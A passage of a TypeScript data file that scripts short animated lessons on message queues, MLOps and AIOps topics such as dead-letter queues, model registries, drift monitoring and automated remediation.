      ['Publish once', [0, 1, 'OrderPlaced {id: 981}']],
      ['Copied to each queue', [1, 2, 'copy'], [1, 3, 'copy'], [1, 4, 'copy']],
      ['Each at its own pace', [2, 'email sent (2 s)'], [3, 'stock reserved (50 ms)'], [4, 'batched hourly']],
      ['One down, others unaffected', [4, '!analytics consumer down'], [4, 'messages wait in its queue'], [2, 'email still fine ✓']],
    ],
  },
  'Delivery Guarantees': {
    cast: ['Producer', 'Broker', 'Consumer'],
    steps: [
      ['At-most-once: may be lost', [0, 1, 'msg (acks=0, no retry)'], [1, 2, '!msg lost in a crash'], [2, 'never sees it']],
      ['At-least-once: may repeat', [1, 2, 'payment #55'], [2, '!processed, ack lost'], [1, 2, 'payment #55 (again)']],
      ['Exactly-once: costly', [0, 1, 'idempotent producer + txn'], [1, 2, 'payment #55 once'], [1, 'slower, Kafka-only']],
      ['Use at-least-once + safe repeats', [2, 'dedupe on payment id'], [2, 'duplicate #55 → skip ✓']],
    ],
  },
  'Idempotent Consumers': {
    cast: ['Broker', 'Payment worker', 'processed_ids'],
    steps: [
      ['Every message has an ID', [0, 1, 'id=81 "charge $10 to Ana"']],
      ['Already handled?', [1, 2, 'SELECT 81?'], [2, 1, 'not found']],
      ['Process + record; skip repeats', [1, 'charge $10 ✓'], [1, 2, 'INSERT 81 (same txn)'], [0, 1, 'id=81 again (redelivery)'], [1, 'found → skip ✓']],
      ['Or make the action repeat-safe', [1, '"SET status=paid" ✓'], [1, '!not "balance += 10"']],
    ],
  },
  'Message Ordering': {
    cast: ['Orders svc', 'Partition 3', 'Partition 5', 'Consumer'],
    steps: [
      ['Same key for related messages', [0, 'key = order-981'], [0, 'key = order-982']],
      ['Same key → same partition', [0, 1, '981: Created'], [0, 1, '981: Paid'], [0, 1, '981: Shipped']],
      ['Read in sequence', [1, 3, 'Created → Paid → Shipped'], [3, 'never Shipped before Paid']],
      ['Other keys run in parallel', [0, 2, '982: Created'], [2, 3, 'handled in parallel'], [3, 'SQS FIFO: MessageGroupId']],
    ],
  },
  'Acknowledgements & Retries': {
    cast: ['SQS queue', 'Worker A', 'Worker B'],
    steps: [
      ['Received + hidden from others', [1, 0, 'ReceiveMessage'], [0, 1, 'msg (visibility 30 s)'], [0, 'hidden from Worker B']],
      ['Success → ack', [1, 'process ✓ (4 s)'], [1, 0, 'DeleteMessage (ack)']],
      ['Broker deletes it', [0, 'msg removed for good']],
      ['No ack in time → retry', [0, 1, 'next msg'], [1, '!crashed mid-way'], [0, '30 s passes → visible'], [0, 2, 'same msg (receive count 2)']],
    ],
  },
  'Dead-Letter Queue (DLQ)': {
    cast: ['orders queue', 'Consumer', 'orders-dlq', 'Engineer'],
    steps: [
      ['A message keeps failing', [0, 1, 'msg {qty: "ten"}'], [1, '!ValidationError'], [0, 1, 'retry'], [1, '!ValidationError']],
      ['After N tries → DLQ', [0, 2, 'maxReceiveCount 5 → moved']],
      ['Everything else continues', [0, 1, 'next 300 msgs ✓'], [2, 'alarm: DLQ depth > 0']],
      ['Inspect, fix, redrive', [3, 2, 'inspect payload'], [3, 'fix the parser bug'], [2, 0, 'start redrive ✓']],
    ],
  },
  'Consumer Lag & Backpressure': {
    cast: ['Producers', 'Queue / topic', 'Consumers', 'Alerting'],
    steps: [
      ['Measure the gap', [1, 'consumer lag 12,000 msgs'], [1, 'oldest message 4 min']],
      ['Growing = falling behind', [0, 1, '500 msg/s in'], [1, 2, '300 msg/s out'], [1, '!lag +200 every second']],
      ['Add consumers or slow producers', [2, 'KEDA: 3 → 8 consumers'], [1, 0, '429 / slow down']],
      ['Alert on lag', [1, 3, '!lag > 5 min for 10 min'], [3, 'page on-call']],
    ],
  },
  'Transactional Outbox': {
    cast: ['Orders svc', 'PostgreSQL', 'Debezium', 'Kafka'],
    steps: [
      ['One transaction, two writes', [0, 1, 'BEGIN'], [0, 1, 'INSERT orders (981)'], [0, 1, 'INSERT outbox (OrderPlaced)']],
      ['Both commit or neither', [0, 1, 'COMMIT'], [1, 'both rows saved ✓'], [1, 'crash before? neither ✓']],
      ['Relay publishes new rows', [2, 1, 'read WAL (CDC)'], [2, 3, 'OrderPlaced 981']],
      ['Mark as sent', [2, 'offset stored'], [1, 'outbox row cleaned up later']],
    ],
  },
  'Event-Driven Architecture': {
    cast: ['Orders', 'EventBridge', 'Billing', 'Shipping', 'Email'],
    steps: [
      ['Do the job, publish an event', [0, 'save order 981'], [0, 1, 'PutEvents OrderPlaced']],
      ['No idea who listens', [0, 'returns 201 to the user'], [1, 'rules match on detail-type']],
      ['Others react', [1, 2, 'charge card'], [1, 3, 'create label'], [1, 4, 'send receipt']],
      ['New feature = new subscriber', [4, 'loyalty team adds a rule'], [1, 4, 'OrderPlaced → +50 points'], [0, 'orders code untouched']],
    ],
  },

  // ───────────── MLOps ─────────────
  'ML Lifecycle': {
    cast: ['S3 data', 'SageMaker', 'Endpoint', 'Monitoring'],
    steps: [
      ['Prepare the data', [0, 'transactions 2024–25 (40 M rows)'], [0, 'clean · label fraud · split 80/20']],
      ['Train and evaluate', [0, 1, 'training set'], [1, 'XGBoost · 25 min on ml.g5'], [1, 'AUC 0.94 vs prod 0.91 ✓']],
      ['Deploy the winner', [1, 2, 'model v8 → fraud-endpoint'], [2, 'p95 18 ms']],
      ['Monitor, then retrain', [2, 3, 'predictions + outcomes'], [3, '!AUC dropping to 0.86'], [3, 0, 'retrain on last 90 days']],
    ],
  },
  'Data Versioning': {
    cast: ['S3 bucket', 'Git (DVC)', 'Training run'],
    steps: [
      ['Big files go to storage', [0, 'train.parquet (40 GB)'], [0, 'dvc push → s3://ml-data']],
      ['Git keeps a small pointer', [0, 1, 'train.parquet.dvc (md5 a1f3…)'], [1, 'git commit "Q2 data"']],
      ['Each run logs its data', [1, 2, 'commit 9c2e + data a1f3'], [2, 'MLflow tag: data=a1f3']],
      ['Reproduce exactly', [2, 1, 'git checkout 9c2e'], [2, 0, 'dvc pull a1f3'], [2, 'same model again ✓']],
    ],
  },
  'Feature Store': {
    cast: ['Spark pipeline', 'Offline (S3)', 'Online (Redis)', 'Fraud model'],
    steps: [
      ['Define features once', [0, 'orders_last_7d'], [0, 'avg_basket_30d']],
      ['History for training', [0, 1, 'daily snapshots, 2 years'], [1, 'point-in-time joins']],
      ['Latest values for serving', [0, 2, 'materialize latest (every 10 min)']],
      ['Same values everywhere', [3, 2, 'user 42 features?'], [2, 3, 'orders_last_7d=3 (2 ms)'], [3, 'no training/serving skew ✓']],
    ],
  },
  'Experiment Tracking': {
    cast: ['train.py', 'MLflow', 'You'],
    steps: [
      ['Log the parameters', [0, 1, 'lr=0.01 depth=6 trees=400'], [0, 1, 'data=a1f3 · git=9c2e']],
      ['Log metrics as it trains', [0, 1, 'loss 0.42 → 0.18'], [0, 1, 'val AUC 0.93']],
      ['Save the model + charts', [0, 1, 'model.pkl'], [0, 1, 'ROC curve, feature importance']],
      ['Compare, pick the best', [2, 1, 'compare runs #12–#18'], [1, 2, 'run #14: AUC 0.94'], [2, 'register run #14']],
    ],
  },
  'Training Pipeline': {
    cast: ['EventBridge', 'Validate', 'Train', 'Evaluate', 'Registry'],
    steps: [
      ['Each stage is a container', [1, 'great_expectations'], [2, 'xgboost:1.7'], [3, 'eval:2.1']],
      ['Run in order', [1, 2, 'clean data (s3://…/v42)'], [2, 3, 'model.tar.gz']],
      ['Started by schedule, data, or code', [0, 1, 'new data landed in S3'], [0, 'or: nightly 02:00 · git push']],
      ['Passes? Register it', [3, 'AUC 0.94 ≥ 0.92 bar ✓'], [3, 4, 'register v9 (pending approval)']],
    ],
  },
  'Model Registry': {
    cast: ['Pipeline', 'MLflow Registry', 'Reviewer', 'Deploy job'],
    steps: [
      ['Register a version', [0, 1, 'fraud-model v9'], [1, 'metrics · data a1f3 · git 9c2e']],
      ['Approve → staging', [2, 1, 'review metrics + bias report'], [2, 1, 'approve v9'], [1, 'v9 → Staging']],
      ['Promote → production', [1, 'v9 → Production'], [1, 'v8 → Archived (kept)']],
      ['Deploy pulls production', [3, 1, 'models:/fraud-model/Production'], [1, 3, 'v9 artifact'], [3, 'rollback = promote v8']],
    ],
  },
  'Model Serving': {
    cast: ['Checkout API', 'KServe', 'Model v9', 'Logs'],
    steps: [
      ['Package the model', [2, 'container: model + runtime'], [1, 'InferenceService fraud (GPU)']],
      ['Live: an autoscaling API', [0, 1, 'POST /v1/models/fraud:predict'], [1, 2, '{amount: 420, country: "BR"}'], [2, 0, '{"fraud": 0.91} · 18 ms']],
      ['Batch: score a whole dataset', [2, 'nightly: 2 M customers'], [2, 'write scores to S3']],
      ['Log every prediction', [1, 3, 'input + output + model v9'], [3, 'used for monitoring']],
    ],
  },
  'Continuous Training (CT)': {
    cast: ['GitHub', 'GitHub Actions', 'SageMaker', 'Monitoring'],
    steps: [
      ['CI tests code and data', [0, 1, 'push: features.py'], [1, 'unit tests + data checks ✓'], [1, 'tiny training run ✓']],
      ['CD ships the pipeline', [1, 2, 'deploy pipeline definition v14']],
      ['Retrain on schedule or drift', [3, 2, '!drift on "country" feature'], [2, 'start pipeline run'], [2, 'trained v10']],
      ['Replace only if better', [2, 'v10 AUC 0.95 > v9 0.94 ✓'], [2, 'register + deploy v10']],
    ],
  },
  'Safe Model Rollout': {
    cast: ['Users', 'Router', 'Model v9', 'Model v10'],
    steps: [
      ['Shadow: compare silently', [1, 2, 'request → answer used'], [1, 3, 'copy → answer logged only'], [3, 'agrees 97% with v9']],
      ['Canary: a small slice', [0, 1, '1,000 requests'], [1, 2, '950'], [1, 3, '50 (5%)']],
      ['A/B: compare results', [2, 'approval rate 91%'], [3, 'approval 93% · fraud same ✓']],
      ['Promote or roll back', [1, 3, '100% → v10'], [3, '!error spike? → back to v9']],
    ],
  },
  'Model Monitoring & Drift': {
    cast: ['Fraud model', 'Evidently', 'Training data', 'Pipeline'],
    steps: [
      ['Log inputs + predictions', [0, 1, '1.2 M predictions/day']],
      ['Compare with training data', [1, 2, 'same distribution?'], [1, '!drift: "country" PSI 0.31'], [1, 'new market launched']],
      ['Track accuracy on outcomes', [1, 'chargebacks arrive (30 days)'], [1, '!precision 0.88 → 0.79']],
      ['Alert and retrain', [1, '!Slack #ml-alerts'], [1, 3, 'trigger retraining']],
    ],
  },
  'GPUs on Kubernetes': {
    cast: ['Training job', 'Kueue', 'Scheduler', 'GPU node'],
    steps: [
      ['GPUs become a resource', [3, 'GPU Operator: drivers ✓'], [3, 'nvidia.com/gpu: 8 (A100)']],
      ['A pod asks for GPUs', [0, 2, 'limits nvidia.com/gpu: 4'], [2, 3, 'place on node with 4 free']],
      ['Fair queueing between teams', [0, 1, 'job from team B'], [1, '!B over quota → wait'], [1, 2, 'admitted when free']],
      ['Scale nodes up and down', [1, 3, 'Karpenter: +1 p4d node'], [3, 'idle 10 min → removed'], [3, 'MIG: 1 GPU → 7 slices']],
    ],
  },
  'LLMOps': {
    cast: ['Prompt repo', 'Eval suite', 'Guardrails', 'Bedrock LLM', 'Langfuse'],
    steps: [
      ['Version prompts like code', [0, 'support-prompt v12'], [0, 'PR reviewed + merged']],
      ['Test every change', [0, 1, 'v12'], [1, '200 golden questions'], [1, 'accuracy 96% (v11: 93%) ✓']],
      ['Filter input and output', [2, 'block prompt injection'], [2, 3, 'clean prompt + context'], [3, 2, 'answer'], [2, 'redact card numbers']],
      ['Trace quality and cost', [3, 4, 'trace: 1.2 s · 850 tokens'], [4, 'cost $0.004 · score 4/5']],
    ],
  },

  // ───────────── AIOps ─────────────
  'What is AIOps': {
    cast: ['Telemetry', 'AIOps engine', 'On-call', 'Runbook'],
    steps: [
      ['Collect everything', [0, 1, 'metrics · logs · traces'], [0, 1, 'deploys · config changes']],
      ['Learn normal, spot odd', [1, '!checkout p99 latency 3× normal']],
      ['Group alerts, find the cause', [1, '47 alerts → 1 incident'], [1, 'likely cause: DB connection pool']],
      ['Notify or fix', [1, 2, 'PagerDuty: 1 incident + context'], [1, 3, 'auto: raise pool size'], [3, 'fixed ✓']],
    ],
  },
  'Anomaly Detection': {
    cast: ['Metric', 'ML model', 'Alerts'],
    steps: [
      ['Study the history', [0, 1, '8 weeks of requests/s']],
      ['Learn the patterns', [1, 'daily peak 12:00'], [1, 'quiet weekends'], [1, 'month-end spike']],
      ['Draw the expected band', [1, 'now: expected 900–1,300 req/s']],
      ['Outside too long? Flag it', [0, 1, '310 req/s for 10 min'], [1, '!far below the band'], [1, 2, 'anomaly: traffic drop']],
    ],
  },
  'Dynamic Thresholds': {
    cast: ['CPU metric', 'Fixed rule', 'Dynamic rule'],
    steps: [
      ['Fixed: noisy or blind', [0, 1, '12:00 · 85%'], [1, '!alert (it\'s just lunch)'], [0, 1, '03:00 · 60%'], [1, 'silent (missed!)']],
      ['Normal per hour and day', [2, '12:00 normal ≈ 85%'], [2, '03:00 normal ≈ 10%']],
      ['Alert on distance from normal', [0, 2, '03:00 · 60%'], [2, '!6× normal for this hour']],
      ['Tune the sensitivity', [2, 'low · medium · high'], [2, 'Azure Monitor: dynamic threshold']],
    ],
  },
  'Alert Correlation & Noise Reduction': {
    cast: ['Services', 'Correlator', 'On-call'],
    steps: [
      ['One fault, a storm of alerts', [0, '!orders-db slow'], [0, 1, '!200 alerts in 3 min']],
      ['Drop duplicates', [1, 'same alert ×5 → 1'], [1, '200 → 40']],
      ['Group by time + topology', [1, 'all depend on orders-db'], [1, '40 → 1 group']],
      ['One incident', [1, 2, 'INC-482: orders-db slow'], [1, 2, '12 services affected (list)']],
    ],
  },
  'Root Cause Analysis': {
    cast: ['Service map', 'Timeline', 'Change log', 'RCA engine'],
    steps: [
      ['Map dependencies', [0, 'web → api → orders-db'], [0, 3, 'graph from traces']],
      ['Who failed first?', [1, 3, 'orders-db 10:02'], [1, 3, 'api 10:03 · web 10:03']],
      ['What changed just before?', [2, 3, 'orders-db param change 10:01']],
      ['Rank causes with evidence', [3, '1. db config change (92%)'], [3, '2. traffic spike (5%)']],
    ],
  },
  'Change Intelligence': {
    cast: ['Argo CD', 'Timeline', 'Incident', 'Engineer'],
    steps: [
      ['Every change sends an event', [0, 1, 'deploy api v2.4 (10:00)'], [0, 1, 'ConfigMap change (10:20)']],
      ['Changes on the same timeline', [1, 'markers on latency graphs']],
      ['Recent changes highlighted', [2, 1, 'what changed? (10:03)'], [1, 2, 'api v2.4, 3 min before']],
      ['One-click rollback', [3, 0, 'rollback api → v2.3'], [2, 'errors back to normal ✓']],
    ],
  },
  'Log Pattern Analysis': {
    cast: ['Loki / Datadog', 'Pattern engine', 'Alerts'],
    steps: [
      ['Mask the variable parts', [0, 1, 'user 42 timeout after 503ms'], [1, 'user <*> timeout after <*>ms']],
      ['Group by shape', [1, '2 M lines → 37 patterns']],
      ['Track each pattern', [1, '"timeout" 50/min (normal)'], [1, '"login ok" 900/min']],
      ['New or spiking? Flag it', [1, '!new: "x509 certificate expired"'], [1, 2, 'alert: new error pattern']],
    ],
  },
  'Predictive Analytics': {
    cast: ['Prometheus', 'Forecast', 'Team'],
    steps: [
      ['Collect long-term usage', [0, 'disk usage, 90 days']],
      ['Fit trend + seasonality', [0, 1, 'predict_linear(disk[7d])'], [1, '+2.1% per day']],
      ['Project it forward', [1, '!disk full in 4 days']],
      ['Act early, in daytime', [1, 2, 'Jira: expand volume'], [2, 'resized Tue 11:00 ✓']],
    ],
  },
  'Automated Remediation': {
    cast: ['Alertmanager', 'Ansible EDA', 'Worker pod', 'On-call'],
    steps: [
      ['Pick a known, low-risk fix', [1, 'stuck worker → restart it']],
      ['Runbook as tested code', [1, 'restart-worker.yml (in Git)'], [1, 'tested in staging ✓']],
      ['Run on alert, with limits', [0, 1, '!QueueStuck firing'], [1, 2, 'rollout restart'], [1, 'max 3 runs per hour']],
      ['Log it; escalate if needed', [1, 3, 'restarted ✓ (FYI, Slack)'], [1, 3, '!still stuck → page']],
    ],
  },
  'AI Ops Assistants': {
    cast: ['Engineer', 'Assistant', 'Telemetry', 'Runbooks'],
    steps: [
      ['Ask in plain language', [0, 1, 'why is checkout slow?']],
      ['It queries your data', [1, 2, 'latency, errors, deploys'], [2, 1, 'p99 up since 10:02'], [2, 1, 'DB pool 100% used']],
      ['It checks past incidents', [1, 3, 'similar cases?'], [3, 1, 'INC-311: pool too small']],
      ['Summary + suggested fix', [1, 0, 'raise pool 20 → 40? approve?'], [0, 'approve ✓'], [1, 'applied + noted in incident']],
    ],
  },
};

export const topicVideos: Record<string, TopicVideo> = Object.assign({}, coreEntries, ...lessonPacks.map((p) => p.videos));
